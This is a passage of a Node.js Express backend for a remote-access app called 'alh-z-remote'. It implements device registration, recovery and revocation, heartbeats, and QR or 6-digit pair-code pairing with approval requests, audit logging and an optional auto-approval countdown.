  req.deviceId = claims.device_id;
  req.device = device;
  next();
}

// ============================================================================
// 4. HEALTH & STATUS ENDPOINTS
// ============================================================================
function buildHealthReport() {
  return {
    ok: true,
    service: "alh-z-remote-backend",
    architecture: "single-file-automatic",
    environment: NODE_ENV,
    uptimeSeconds: Math.floor(process.uptime()),
    config: {
      automaticMode: true,
      turnConfigured: isTurnConfigured,
    },
    realtime: {
      registeredDevices: devicesById.size,
      connectedDevices: deviceSockets.size,
      activePairs: [...devicePairsById.values()].filter((p) => p.status === "active").length,
      activeSessions: [...remoteSessionsById.values()].filter((s) =>
        ["requested", "approved", "active"].includes(s.status)
      ).length,
    },
    telegram: telegramBridge.getStatusSummary(),
    timestamp: new Date().toISOString(),
  };
}

app.get("/health", (_req, res) => {
  res.status(200).json(buildHealthReport());
});

app.get("/api/status", (_req, res) => {
  res.status(200).json(buildHealthReport());
});

app.get("/api/diagnostics/ping", requireDeviceAuth, async (req, res) => {
  const ice = await buildIceServersAsync(req.deviceId);
  return res.status(200).json({
    ok: true,
    authenticated: true,
    device_id: req.deviceId,
    device_registered: devicesById.has(req.deviceId),
    ws_connected: deviceSockets.has(req.deviceId),
    turn_configured: ice.turnConfigured,
    turn_provider: ice.turnProvider,
    stun_count: ice.stunCount,
    turn_count: ice.turnCount,
    server_time: new Date().toISOString(),
  });
});

app.get("/api/ice-servers", requireDeviceAuth, async (req, res) => {
  const ice = await buildIceServersAsync(req.deviceId);
  return res.json({
    ice_servers: ice.iceServers,
    turn_configured: ice.turnConfigured,
    turn_provider: ice.turnProvider,
    stun_count: ice.stunCount,
    turn_count: ice.turnCount,
  });
});

// ============================================================================
// 5. AUTOMATIC DEVICE SESSION & MANAGEMENT API
// ============================================================================
app.post("/api/auth/device-session", (req, res, next) => {
  try {
    const schema = z.object({
      hardware_fingerprint: z.string().trim().min(8).max(128),
      device_name: z.string().trim().min(1).max(80).default("Android Device"),
      manufacturer: z.string().trim().min(1).max(60).default("Android"),
      model: z.string().trim().min(1).max(80).default("Smartphone"),
      android_version: z.string().trim().min(1).max(32).default("14"),
      sdk_int: z.number().int().min(21).max(50).default(34),
      app_version: z.string().trim().min(1).max(32).default("1.0.0"),
      permanent_pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
    });

    const parsed = schema.safeParse(req.body);
    if (!parsed.success) {
      return res.status(400).json({ error: "Invalid device session payload.", details: parsed.error.flatten() });
    }

    const payload = parsed.data;
    const deviceId = deterministicUuid(`alhz:${payload.hardware_fingerprint}`);
    const now = new Date().toISOString();
    const existing = devicesById.get(deviceId);
    const isNewRegistration = !existing || !existing.permanent_pair_code;

    let permanentPairCode;
    let recoverySecret = null;
    let recoverySecretHash = existing?.recovery_secret_hash || null;

    if (!isNewRegistration) {
      // Immutable: never overwrite an existing device's permanent Pair Code
      permanentPairCode = existing.permanent_pair_code;
      if (payload.permanent_pair_code && payload.permanent_pair_code !== permanentPairCode) {
        logInfo("identity", "Blocked attempt to overwrite immutable permanent pair code", {
          code: "PAIR_CODE_IMMUTABLE",
          deviceId,
        });
      }
    } else {
      permanentPairCode = allocateUniquePermanentPairCode(payload.permanent_pair_code || null);
      recoverySecret = crypto.randomBytes(24).toString("base64url");
      recoverySecretHash = sha256Hex(recoverySecret);
    }

    const device = {
      id: deviceId,
      owner_id: deviceId,
      device_name: payload.device_name,
      hardware_fingerprint: payload.hardware_fingerprint,
      manufacturer: payload.manufacturer,
      model: payload.model,
      android_version: payload.android_version,
      sdk_int: payload.sdk_int,
      app_version: payload.app_version,
      permanent_pair_code: permanentPairCode,
      registration_status: "registered",
      recovery_secret_hash: recoverySecretHash,
      auto_approve_enabled: Boolean(existing?.auto_approve_enabled ?? false),
      auto_approve_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
      is_online: true,
      is_verified: true,
      is_revoked: false,
      last_seen_at: now,
      created_at: existing?.created_at || now,
      updated_at: now,
    };

    devicesById.set(deviceId, device);
    deviceIdByPermanentPairCode.set(permanentPairCode, deviceId);
    persistStateToDisk();

    if (permanentPairCode) {
      const pairCodeHash = sha256Hex(permanentPairCode);
      const existingToken = [...pairingTokensById.values()].find(
        (t) => t.target_device_id === deviceId && t.pair_code_hash === pairCodeHash
      );
      if (!existingToken) {
        const rawToken = crypto.randomBytes(24).toString("base64url");
        const tokenId = crypto.randomUUID();
        const expiresAt = new Date(Date.now() + 30 * 24 * 3600 * 1000);
        pairingTokensById.set(tokenId, {
          id: tokenId,
          target_device_id: deviceId,
          target_user_id: deviceId,
          token_hash: sha256Hex(rawToken),
          pair_code_hash: pairCodeHash,
          pair_code: permanentPairCode,
          method: "pair_code",
          is_used: false,
          used_at: null,
          expires_at: expiresAt.toISOString(),
          created_at: now,
        });
      }
    }

    const accessToken = signDeviceToken(deviceId, payload.hardware_fingerprint);

    logInfo("identity", isNewRegistration ? "Initial device registration completed" : "Existing device reconnected", {
      deviceId,
      isNewRegistration,
    });

    return res.json({
      access_token: accessToken,
      refresh_token: "",
      user_id: deviceId,
      is_new_registration: isNewRegistration,
      ...(recoverySecret ? { recovery_secret: recoverySecret } : {}),
      device: sanitizeDeviceForResponse(device),
    });
  } catch (err) {
    next(err);
  }
});

// Authenticated permanent device recovery (restores original device_id & immutable pair code)
app.post("/api/devices/recover", strictPairingLimiter, (req, res) => {
  const schema = z
    .object({
      device_id: z.string().uuid().optional(),
      permanent_pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
      recovery_secret: z.string().trim().min(16).max(128),
    })
    .refine((v) => Boolean(v.device_id || v.permanent_pair_code), "Provide device_id or permanent_pair_code.");

  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({
      code: "DEVICE_RECOVERY_FAILED",
      error: "Invalid recovery request payload.",
    });
  }

  const { device_id, permanent_pair_code, recovery_secret } = parsed.data;
  const resolvedId = device_id || (permanent_pair_code ? deviceIdByPermanentPairCode.get(permanent_pair_code) : null);
  const device = resolvedId ? devicesById.get(resolvedId) : null;

  if (!device || device.is_revoked) {
    return res.status(404).json({
      code: "DEVICE_NOT_REGISTERED",
      error: "Registered device not found for recovery.",
    });
  }

  if (!device.recovery_secret_hash) {
    return res.status(403).json({
      code: "DEVICE_RECOVERY_FAILED",
      error: "Recovery credentials are not configured for this device.",
    });
  }

  const providedHash = Buffer.from(sha256Hex(recovery_secret), "hex");
  const expectedHash = Buffer.from(device.recovery_secret_hash, "hex");
  if (providedHash.length !== expectedHash.length || !crypto.timingSafeEqual(providedHash, expectedHash)) {
    logError("identity", "Device recovery rejected due to invalid credential", {
      code: "DEVICE_RECOVERY_FAILED",
      deviceId: device.id,
    });
    return res.status(403).json({
      code: "DEVICE_RECOVERY_FAILED",
      error: "Recovery verification failed. Original device identity preserved.",
    });
  }

  device.last_seen_at = new Date().toISOString();
  device.is_online = true;
  persistStateToDisk();

  const accessToken = signDeviceToken(device.id, device.hardware_fingerprint);
  logInfo("identity", "Device identity recovered successfully", {
    code: "DEVICE_RECOVERED",
    deviceId: device.id,
  });

  return res.json({
    code: "DEVICE_RECOVERED",
    access_token: accessToken,
    refresh_token: "",
    user_id: device.id,
    device: sanitizeDeviceForResponse(device),
  });
});

// Explicit immutability guard: reject attempts to alter a device's permanent Pair Code
function rejectPairCodeModification(_req, res) {
  return res.status(403).json({
    code: "PAIR_CODE_IMMUTABLE",
    error: "Permanent Pair Code is immutable and cannot be modified or regenerated.",
  });
}
app.put("/api/devices/:id/pair-code", requireDeviceAuth, rejectPairCodeModification);
app.patch("/api/devices/:id/pair-code", requireDeviceAuth, rejectPairCodeModification);

app.get("/api/devices/me", requireDeviceAuth, (req, res) => {
  const result = new Map();
  if (!req.device.is_revoked) {
    result.set(req.device.id, req.device);
  }
  for (const pair of devicePairsById.values()) {
    if (pair.status !== "active") continue;
    const peerId =
      pair.controller_device_id === req.deviceId
        ? pair.target_device_id
        : pair.target_device_id === req.deviceId
          ? pair.controller_device_id
          : null;
    if (peerId) {
      const peer = devicesById.get(peerId);
      if (peer && !peer.is_revoked) {
        result.set(peer.id, { ...peer, pair_id: pair.id, is_online: deviceSockets.has(peer.id) || peer.is_online });
      }
    }
  }
  return res.json({ devices: [...result.values()] });
});

app.post("/api/devices/register", requireDeviceAuth, (req, res, next) => {
  try {
    const schema = z.object({
      device_name: z.string().trim().min(1).max(80),
      hardware_fingerprint: z.string().trim().min(8).max(128).optional(),
      manufacturer: z.string().trim().min(1).max(60).default("Android"),
      model: z.string().trim().min(1).max(80).default("Smartphone"),
      android_version: z.string().trim().min(1).max(32).default("14"),
      sdk_int: z.number().int().min(21).max(50).default(34),
      app_version: z.string().trim().min(1).max(32).default("1.0.0"),
    });

    const parsed = schema.safeParse(req.body);
    if (!parsed.success) {
      return res.status(400).json({ error: "Invalid device registration payload.", details: parsed.error.flatten() });
    }

    const payload = parsed.data;
    const now = new Date().toISOString();
    const updated = {
      ...req.device,
      device_name: payload.device_name,
      hardware_fingerprint: payload.hardware_fingerprint || req.device.hardware_fingerprint,
      manufacturer: payload.manufacturer,
      model: payload.model,
      android_version: payload.android_version,
      sdk_int: payload.sdk_int,
      app_version: payload.app_version,
      is_online: true,
      is_verified: true,
      is_revoked: false,
      last_seen_at: now,
      updated_at: now,
    };
    devicesById.set(req.deviceId, updated);
    return res.status(201).json({ device: updated });
  } catch (err) {
    next(err);
  }
});

app.post("/api/devices/revoke", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    device_id: z.string().uuid(),
    reason: z.string().trim().max(120).optional(),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: "Valid device_id UUID is required." });

  const { device_id, reason } = parsed.data;
  if (device_id !== req.deviceId) {
    return res.status(403).json({ error: "Cannot revoke another device." });
  }

  req.device.is_revoked = true;
  req.device.is_online = false;
  req.device.updated_at = new Date().toISOString();

  for (const pair of devicePairsById.values()) {
    if (pair.controller_device_id === device_id || pair.target_device_id === device_id) {
      pair.status = "revoked";
    }
  }
  for (const sess of remoteSessionsById.values()) {
    if (
      (sess.controller_device_id === device_id || sess.target_device_id === device_id) &&
      ["requested", "approved", "active"].includes(sess.status)
    ) {
      sess.status = "ended";
      sess.ended_at = new Date().toISOString();
      sess.end_reason = reason || "device_revoked";
    }
  }

  const sockets = deviceSockets.get(device_id);
  if (sockets) {
    for (const ws of sockets) ws.close(4003, "Device revoked");
    deviceSockets.delete(device_id);
  }
  persistStateToDisk();

  return res.json({ revoked: true, device_id });
});

app.get("/api/devices/:id/status", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.id);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid device UUID." });

  const deviceId = idCheck.data;
  const device = devicesById.get(deviceId);
  if (!device) return res.status(404).json({ error: "Device not found." });

  const authorized = deviceId === req.deviceId || isDevicesActivelyPaired(req.deviceId, deviceId);
  if (!authorized) return res.status(403).json({ error: "Unauthorized access to device status." });

  return res.json({
    device: {
      ...device,
      is_online: deviceSockets.has(deviceId) || device.is_online,
    },
    telemetry: deviceTelemetryById.get(deviceId) || null,
    ws_online: deviceSockets.has(deviceId),
  });
});

app.post("/api/devices/heartbeat", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    telemetry: z.record(z.any()).default({}),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid heartbeat payload." });
  }

  const now = new Date().toISOString();
  req.device.is_online = true;
  req.device.last_seen_at = now;
  req.device.updated_at = now;

  const prev = deviceTelemetryById.get(req.deviceId) || {};
  const mergedTelemetry = {
    ...prev,
    ...parsed.data.telemetry,
    deviceId: req.deviceId,
    deviceName: req.device.device_name,
    manufacturer: req.device.manufacturer,
    lastSeenAt: now,
    connectionStatus: "Online",
  };
  deviceTelemetryById.set(req.deviceId, mergedTelemetry);

  for (const pair of devicePairsById.values()) {
    if (pair.status !== "active") continue;
    const peerId =
      pair.controller_device_id === req.deviceId
        ? pair.target_device_id
        : pair.target_device_id === req.deviceId
          ? pair.controller_device_id
          : null;
    if (peerId) {
      sendToDeviceSockets(peerId, {
        type: "device_heartbeat",
        device_id: req.deviceId,
        device: req.device,
        telemetry: mergedTelemetry,
      });
    }
  }

  return res.json({
    ok: true,
    device: req.device,
    telemetry: mergedTelemetry,
    last_seen_at: now,
  });
});

// ============================================================================
// 6. PAIRING API (QR CODE & 6-DIGIT PAIR CODE)
// ============================================================================
function mapRequestStatus(status) {
  switch (String(status || "").toLowerCase()) {
    case "pending":
      return "PENDING";
    case "delivered":
      return "DELIVERED";
    case "approved":
      return "APPROVED";
    case "auto_approved":
      return "AUTO_APPROVED";
    case "rejected":
      return "REJECTED";
    case "cancelled":
      return "CANCELLED";
    case "expired":
      return "EXPIRED";
    default:
      return String(status || "PENDING").toUpperCase();
  }
}

function recordPairingAuditLog({
  requestId = null,
  controllerDeviceId = null,
  targetDeviceId = null,
  eventType,
  statusBefore = null,
  statusAfter = null,
  approvalMethod = null,
  details = {},
}) {
  const entry = {
    id: crypto.randomUUID(),
    request_id: requestId,
    controller_device_id: controllerDeviceId,
    target_device_id: targetDeviceId,
    event_type: eventType,
    status_before: statusBefore,
    status_after: statusAfter,
    approval_method: approvalMethod,
    details,
    created_at: new Date().toISOString(),
  };
  approvalAuditLogs.push(entry);
  if (approvalAuditLogs.length > 500) {
    approvalAuditLogs.splice(0, approvalAuditLogs.length - 500);
  }
  return entry;
}

function buildEnrichedConnectionRequest(connReq) {
  if (!connReq) return null;
  const ctrlDev = devicesById.get(connReq.controller_device_id);
  const targetDev = devicesById.get(connReq.target_device_id);
  const targetOnline = Boolean(
    deviceSockets.has(connReq.target_device_id) || isDeviceCurrentlyReachable(connReq.target_device_id)
  );
  return {
    ...connReq,
    request_id: connReq.id,
    request_status: mapRequestStatus(connReq.status),
    controller_device_name: ctrlDev?.device_name || ctrlDev?.model || "Controller Device",
    controller_user_email: ctrlDev?.model || "Paired Device",
    target_device_name: targetDev?.device_name || targetDev?.model || "Target Device",
    target_online: targetOnline,
    auto_approve_enabled: Boolean(targetDev?.auto_approve_enabled ?? false),
    countdown_seconds: Number(connReq.countdown_seconds || AUTO_APPROVE_COUNTDOWN_SECONDS),
  };
}

function notifyControllerOfRequestStatus(connRequest) {
  if (!connRequest) return;
  const enriched = buildEnrichedConnectionRequest(connRequest);
  sendToDeviceSockets(connRequest.controller_device_id, {
    type: "pairing_request_status",
    request_id: connRequest.id,
    request_status: enriched.request_status,
    target_online: enriched.target_online,
    auto_approve_enabled: enriched.auto_approve_enabled,
    countdown_seconds: enriched.countdown_seconds,
    request: enriched,
  });
}

function markPairingRequestDelivered(connRequest, source = "ack") {
  if (!connRequest) return { changed: false, request: null };
  const targetDevice = devicesById.get(connRequest.target_device_id);
  const nowIso = new Date().toISOString();
  let changed = false;

  if (connRequest.status === "pending") {
    const prevStatus = connRequest.status;
    connRequest.status = "delivered";
    connRequest.delivered_at = connRequest.delivered_at || nowIso;
    if (targetDevice?.auto_approve_enabled && !connRequest.countdown_started_at) {
      connRequest.countdown_started_at = nowIso;
    }
    connRequest.countdown_seconds = AUTO_APPROVE_COUNTDOWN_SECONDS;
    connRequest.updated_at = nowIso;
    changed = true;
    recordPairingAuditLog({
      requestId: connRequest.id,
      controllerDeviceId: connRequest.controller_device_id,
      targetDeviceId: connRequest.target_device_id,
      eventType: "request_delivered",
      statusBefore: prevStatus,
      statusAfter: "delivered",
      details: {
        source,
        auto_approve_enabled: Boolean(targetDevice?.auto_approve_enabled),
      },
    });
  } else if (connRequest.status === "delivered" && targetDevice?.auto_approve_enabled && !connRequest.countdown_started_at) {
    connRequest.countdown_started_at = nowIso;
    connRequest.updated_at = nowIso;
    changed = true;
  }

  if (changed) {
    persistStateToDisk();
    notifyControllerOfRequestStatus(connRequest);
  }
  return { changed, request: buildEnrichedConnectionRequest(connRequest) };
}

function handleCreatePairing(req, res) {
  const schema = z.object({
    target_device_id: z.string().uuid().optional(),
    method: z.enum(["qr_code", "pair_code"]).default("qr_code"),
    preferred_pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
    pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid pairing creation payload.", details: parsed.error.flatten() });
  }

  const targetDeviceId = parsed.data.target_device_id || req.deviceId;
  if (targetDeviceId !== req.deviceId) {
    return res.status(403).json({ error: "Can only generate pairing credentials for this device." });
  }

  const targetDevice = devicesById.get(targetDeviceId);
  const existingPermanent = targetDevice?.permanent_pair_code || req.device?.permanent_pair_code;
  const pairCode = existingPermanent ||
    allocateUniquePermanentPairCode(parsed.data.preferred_pair_code || parsed.data.pair_code || null);

  if (!existingPermanent) {
    if (targetDevice) targetDevice.permanent_pair_code = pairCode;
    if (req.device) req.device.permanent_pair_code = pairCode;
    deviceIdByPermanentPairCode.set(pairCode, targetDeviceId);
    persistStateToDisk();
  } else if (
    (parsed.data.preferred_pair_code && parsed.data.preferred_pair_code !== existingPermanent) ||
    (parsed.data.pair_code && parsed.data.pair_code !== existingPermanent)
  ) {
    logInfo("pairing", "Ignored client attempt to alter immutable permanent pair code", {
      code: "PAIR_CODE_IMMUTABLE",
      targetDeviceId,
    });
  }

  const nowIso = new Date().toISOString();
  for (const t of pairingTokensById.values()) {
    if (t.target_device_id === targetDeviceId && t.pair_code_hash !== sha256Hex(pairCode)) {
      t.is_used = true;
      t.used_at = nowIso;
    }
  }

  const expiresAt = new Date(Date.now() + 30 * 24 * 3600 * 1000);
  const rawToken = crypto.randomBytes(24).toString("base64url");
  const tokenId = crypto.randomUUID();

  pairingTokensById.set(tokenId, {
    id: tokenId,
    target_device_id: targetDeviceId,
    target_user_id: targetDeviceId,
    token_hash: sha256Hex(rawToken),
    pair_code_hash: sha256Hex(pairCode),
    pair_code: pairCode,
    method: parsed.data.method,
    is_used: false,
    used_at: null,
    expires_at: expiresAt.toISOString(),
    created_at: nowIso,
  });
  persistStateToDisk();

  const qrPayload = JSON.stringify({
    v: 1,
    app: "alhz-remote",
    token: rawToken,
    target_device_id: targetDeviceId,
    exp: expiresAt.getTime(),
  });

  return res.status(201).json({
    token_id: tokenId,
    target_device_id: targetDeviceId,
    pair_code: pairCode,
    qr_payload: qrPayload,
    expires_at: expiresAt.getTime(),
  });
}

function handleVerifyPairing(req, res) {
  const schema = z
    .object({
      controller_device_id: z.string().uuid().optional(),
      qr_token: z.string().trim().min(10).max(256).optional(),
      pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
    })
    .refine((v) => Boolean(v.qr_token || v.pair_code), "Provide either qr_token or pair_code.");

  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid pairing verification payload.", details: parsed.error.flatten() });
  }

  const controllerDeviceId = parsed.data.controller_device_id || req.deviceId;
  if (controllerDeviceId !== req.deviceId) {
    return res.status(403).json({ error: "Controller device mismatch." });
  }

  const bruteKey = `${controllerDeviceId}:${req.ip}`;
  const bruteStatus = checkPairingBruteForce(bruteKey);
  if (bruteStatus.blocked) {
    return res.status(429).json({
      error: `Too many invalid pairing attempts. Retry in ${bruteStatus.retryAfterSec} seconds.`,
    });
  }

  const { qr_token, pair_code } = parsed.data;
  const matchField = qr_token ? "token_hash" : "pair_code_hash";
  const digest = sha256Hex(qr_token || pair_code);
  const nowMs = Date.now();

  let matchedToken = null;
  // Step 1: Active token match
  for (const t of pairingTokensById.values()) {
    if (!t.is_used && new Date(t.expires_at).getTime() > nowMs && t[matchField] === digest) {
      matchedToken = t;
      break;
    }
  }

  // Step 2: Permanent pair_code always stays valid — match any persisted token or reactivate
  if (!matchedToken && pair_code) {
    for (const t of pairingTokensById.values()) {
      if (t.pair_code_hash === digest || t.pair_code === pair_code) {
        matchedToken = t;
        matchedToken.is_used = false;
        matchedToken.expires_at = new Date(nowMs + 30 * 24 * 3600 * 1000).toISOString();
        break;
      }
    }
  }

  // Step 3: Direct lookup against permanent_pair_code registry (offline-safe & restart-safe)
  if (!matchedToken && pair_code) {
    const targetId = deviceIdByPermanentPairCode.get(pair_code);
    const directTarget = targetId ? devicesById.get(targetId) : null;
    const candidateTarget =
      directTarget && !directTarget.is_revoked
        ? directTarget
        : [...devicesById.values()].find(
            (d) => d.permanent_pair_code === pair_code && !d.is_revoked
          );
    if (candidateTarget) {
      if (candidateTarget.id === controllerDeviceId) {
        return res.status(400).json({
          code: "PAIR_CODE_INVALID",
          error: "Cannot pair a device with itself.",
        });
      }
      const rawToken = crypto.randomBytes(24).toString("base64url");
      const tokenId = crypto.randomUUID();
      const nowIso = new Date(nowMs).toISOString();
      const expiresAt = new Date(nowMs + 30 * 24 * 3600 * 1000);
      matchedToken = {
        id: tokenId,
        target_device_id: candidateTarget.id,
        target_user_id: candidateTarget.id,
        token_hash: sha256Hex(rawToken),
        pair_code_hash: digest,
        pair_code,
        method: "pair_code",
        is_used: false,
        used_at: null,
        expires_at: expiresAt.toISOString(),
        created_at: nowIso,
      };
      pairingTokensById.set(tokenId, matchedToken);
    }
  }

  if (!matchedToken) {
    recordFailedPairingAttempt(bruteKey);
    logError("pairing", "Verification failed", {
      code: "PAIR_CODE_INVALID",
      controllerDeviceId,
      method: qr_token ? "qr_code" : "pair_code",
    });
    return res.status(404).json({
      code: "PAIR_CODE_INVALID",
      error: "Pairing code or QR token is invalid or expired.",
    });
  }

  if (matchedToken.target_device_id === controllerDeviceId) {
    return res.status(400).json({
      code: "PAIR_CODE_INVALID",
      error: "Cannot pair a device with itself.",
    });
  }

  const targetDevice = devicesById.get(matchedToken.target_device_id);
  if (!targetDevice || targetDevice.is_revoked) {
    return res.status(404).json({
      code: "TARGET_NOT_FOUND",
      error: "Target Device not found or has been revoked.",
    });
  }

  const targetSocketCount = deviceSockets.get(matchedToken.target_device_id)?.size || 0;
  const targetOnline = Boolean(
    targetSocketCount > 0 || isDeviceCurrentlyReachable(matchedToken.target_device_id)
  );
  if (!targetOnline) {
    logInfo("pairing", "Target device offline during pairing claim — queuing approval request", {
      code: "TARGET_OFFLINE",
      controllerDeviceId,
      targetDeviceId: matchedToken.target_device_id,
    });
  }

  matchedToken.used_at = new Date(nowMs).toISOString();
  clearFailedPairingAttempts(bruteKey);

  // Separate persistent Approval Request queue TTL (24 hours) from Target offline status
  const requestExpiresAt = new Date(nowMs + PAIRING_QUEUE_TTL_MS).toISOString();

  // Deduplicate existing active pending/delivered pairing request between this Controller & Target
  let connRequest = null;
  for (const r of connectionRequestsById.values()) {
    if (
      r.controller_device_id === controllerDeviceId &&
      r.target_device_id === matchedToken.target_device_id &&
      r.request_type === "pairing" &&
      ["pending", "delivered"].includes(r.status) &&
      new Date(r.expires_at).getTime() > nowMs
    ) {
      r.pairing_token_id = matchedToken.id;
      r.expires_at = requestExpiresAt;
      r.updated_at = new Date(nowMs).toISOString();
      connRequest = r;
      break;
    }
  }
  const isDeduplicated = Boolean(connRequest);

  if (!connRequest) {
    const reqId = crypto.randomUUID();
    const nowIso = new Date(nowMs).toISOString();
    connRequest = {
      id: reqId,
      pairing_token_id: matchedToken.id,
      controller_device_id: controllerDeviceId,
      target_device_id: matchedToken.target_device_id,
      controller_user_id: controllerDeviceId,
      target_user_id: matchedToken.target_device_id,
      request_type: "pairing",
      status: "pending",
      pair_code_used: pair_code || null,
      delivered_at: null,
      countdown_started_at: null,
      countdown_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
      approval_method: null,
      expires_at: requestExpiresAt,
      responded_at: null,
      created_at: nowIso,
      updated_at: nowIso,
    };
    connectionRequestsById.set(reqId, connRequest);
    recordPairingAuditLog({
      requestId: reqId,
      controllerDeviceId,
      targetDeviceId: matchedToken.target_device_id,
      eventType: targetOnline ? "request_queued_online" : "request_queued_offline",
      statusBefore: null,
      statusAfter: "pending",
      details: {
        method: qr_token ? "qr_code" : "pair_code",
        target_online: targetOnline,
      },
    });
  }

  persistStateToDisk();

  const enrichedRequest = buildEnrichedConnectionRequest(connRequest);
  sendToDeviceSockets(matchedToken.target_device_id, {
    type: "pairing_request",
    request: enrichedRequest,
  });

  logInfo("pairing", "Pairing request created/queued", {
    code: targetOnline ? "PAIR_CODE_VALID" : "TARGET_OFFLINE",
    requestId: enrichedRequest.id,
    controllerDeviceId,
    targetDeviceId: matchedToken.target_device_id,
    targetOnline,
    autoApproveEnabled: Boolean(targetDevice.auto_approve_enabled),
    method: qr_token ? "qr_code" : "pair_code",
  });

  return res.status(isDeduplicated ? 200 : 201).json({
    code: targetOnline ? "PAIR_CODE_VALID" : "TARGET_OFFLINE",
    deduplicated: isDeduplicated,
    target_online: targetOnline,
    auto_approve_enabled: Boolean(targetDevice.auto_approve_enabled),
    request: enrichedRequest,
  });
}

function finalizePairingDecision(connRequest, { decision, approvalMethod = null }) {
  const nowMs = Date.now();
  const nowIso = new Date(nowMs).toISOString();
  const prevStatus = connRequest.status;
  const targetDevice = devicesById.get(connRequest.target_device_id);

  const normalizedDecision =
    decision === "auto_approved" || approvalMethod === "auto_3s"
      ? "auto_approved"
      : decision;

  if (normalizedDecision === "auto_approved") {
    if (!targetDevice?.auto_approve_enabled) {
      return {
        ok: false,
        httpStatus: 403,
        code: "AUTO_APPROVAL_DISABLED",
        error: "Auto Approval Mode is OFF on Target device. Explicit manual approval is required.",
      };
    }
    const anchorIso = connRequest.countdown_started_at || connRequest.delivered_at || connRequest.created_at;
    const elapsedMs = nowMs - new Date(anchorIso).getTime();
    if (!Number.isFinite(elapsedMs) || elapsedMs < AUTO_APPROVE_MIN_ELAPSED_MS) {
      return {
        ok: false,
        httpStatus: 409,
        code: "COUNTDOWN_NOT_ELAPSED",
        error: "3-second Auto Approval countdown has not completed on the server.",
      };
    }
  }

  connRequest.status = normalizedDecision;
  connRequest.responded_at = nowIso;
  connRequest.updated_at = nowIso;

  let pair = null;
  if (normalizedDecision === "approved" || normalizedDecision === "auto_approved") {
    const tokenObj = pairingTokensById.get(connRequest.pairing_token_id);
    const pairedVia = tokenObj?.method === "qr_code" ? "qr_code" : "pair_code";
    connRequest.approval_method =
      approvalMethod ||
      (normalizedDecision === "auto_approved" ? "auto_3s" : pairedVia === "qr_code" ? "qr_code" : "manual");

    const existing = findActivePair(connRequest.controller_device_id, connRequest.target_device_id);
    if (existing) {
      existing.paired_via = pairedVia;
      existing.updated_at = nowIso;
      pair = existing;
    } else {
      const pairId = crypto.randomUUID();
      pair = {
        id: pairId,
        controller_device_id: connRequest.controller_device_id,
        target_device_id: connRequest.target_device_id,
        controller_user_id: connRequest.controller_device_id,
        target_user_id: connRequest.target_device_id,
        status: "active",
        paired_via: pairedVia,
        created_at: nowIso,
      };
      devicePairsById.set(pairId, pair);
    }

    // Expire any older duplicate in-flight pairing requests
    for (const r of connectionRequestsById.values()) {
      if (
        r.id !== connRequest.id &&
        r.controller_device_id === connRequest.controller_device_id &&
        r.target_device_id === connRequest.target_device_id &&
        r.request_type === "pairing" &&
        ["pending", "delivered"].includes(r.status)
      ) {
        r.status = "expired";
        r.responded_at = nowIso;
        r.updated_at = nowIso;
      }
    }
  } else {
    connRequest.approval_method = normalizedDecision === "cancelled" ? "cancelled" : "manual";
  }

  recordPairingAuditLog({
    requestId: connRequest.id,
    controllerDeviceId: connRequest.controller_device_id,
    targetDeviceId: connRequest.target_device_id,
    eventType: `request_${normalizedDecision}`,
    statusBefore: prevStatus,
    statusAfter: normalizedDecision,
    approvalMethod: connRequest.approval_method,
  });

  persistStateToDisk();

  const enrichedRequest = buildEnrichedConnectionRequest(connRequest);
  const decisionEnvelope = {
    type: "pairing_decision",
    request_id: connRequest.id,
    decision: normalizedDecision,
    request_status: enrichedRequest.request_status,
    approval_method: connRequest.approval_method,
    target_device_id: connRequest.target_device_id,
    pair,
    request: enrichedRequest,
  };
  sendToDeviceSockets(connRequest.controller_device_id, decisionEnvelope);
  sendToDeviceSockets(connRequest.target_device_id, decisionEnvelope);
  notifyControllerOfRequestStatus(connRequest);

  return {
    ok: true,
    status: normalizedDecision,
    request_status: enrichedRequest.request_status,
    approval_method: connRequest.approval_method,
    pair,
    request: enrichedRequest,
  };
}

function handleConfirmPairing(req, res) {
  const schema = z.object({
    request_id: z.string().uuid(),
    decision: z.enum(["approved", "auto_approved", "rejected", "cancelled"]),
    approval_method: z.enum(["manual", "auto_3s", "qr_code", "cancelled"]).optional(),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid confirmation payload.", details: parsed.error.flatten() });
  }

  const { request_id, decision, approval_method } = parsed.data;
  const connRequest = connectionRequestsById.get(request_id);

  if (
    !connRequest ||
    connRequest.target_device_id !== req.deviceId ||
    !["pending", "delivered"].includes(connRequest.status)
  ) {
    return res.status(404).json({ error: "Pending pairing request not found or already processed." });
  }

  if (new Date(connRequest.expires_at).getTime() <= Date.now()) {
    connRequest.status = "expired";
    connRequest.responded_at = new Date().toISOString();
    persistStateToDisk();
    notifyControllerOfRequestStatus(connRequest);
    return res.status(410).json({ error: "Pairing request has expired." });
  }

  const outcome = finalizePairingDecision(connRequest, {
    decision,
    approvalMethod: approval_method || null,
  });

  if (!outcome.ok) {
    return res.status(outcome.httpStatus || 400).json({
      code: outcome.code,
      error: outcome.error,
    });
  }

  return res.json({
    status: outcome.status,
    request_status: outcome.request_status,
    approval_method: outcome.approval_method,
    pair: outcome.pair,
    request: outcome.request,
  });
}

app.get("/api/devices/auto-approval", requireDeviceAuth, (req, res) => {
  return res.json({
    device_id: req.deviceId,
    auto_approve_enabled: Boolean(req.device.auto_approve_enabled ?? false),
    countdown_seconds: AUTO_APPROVE_COUNTDOWN_SECONDS,
  });
});

function handleUpdateAutoApproval(req, res) {
  const schema = z
    .object({
      enabled: z.boolean().optional(),
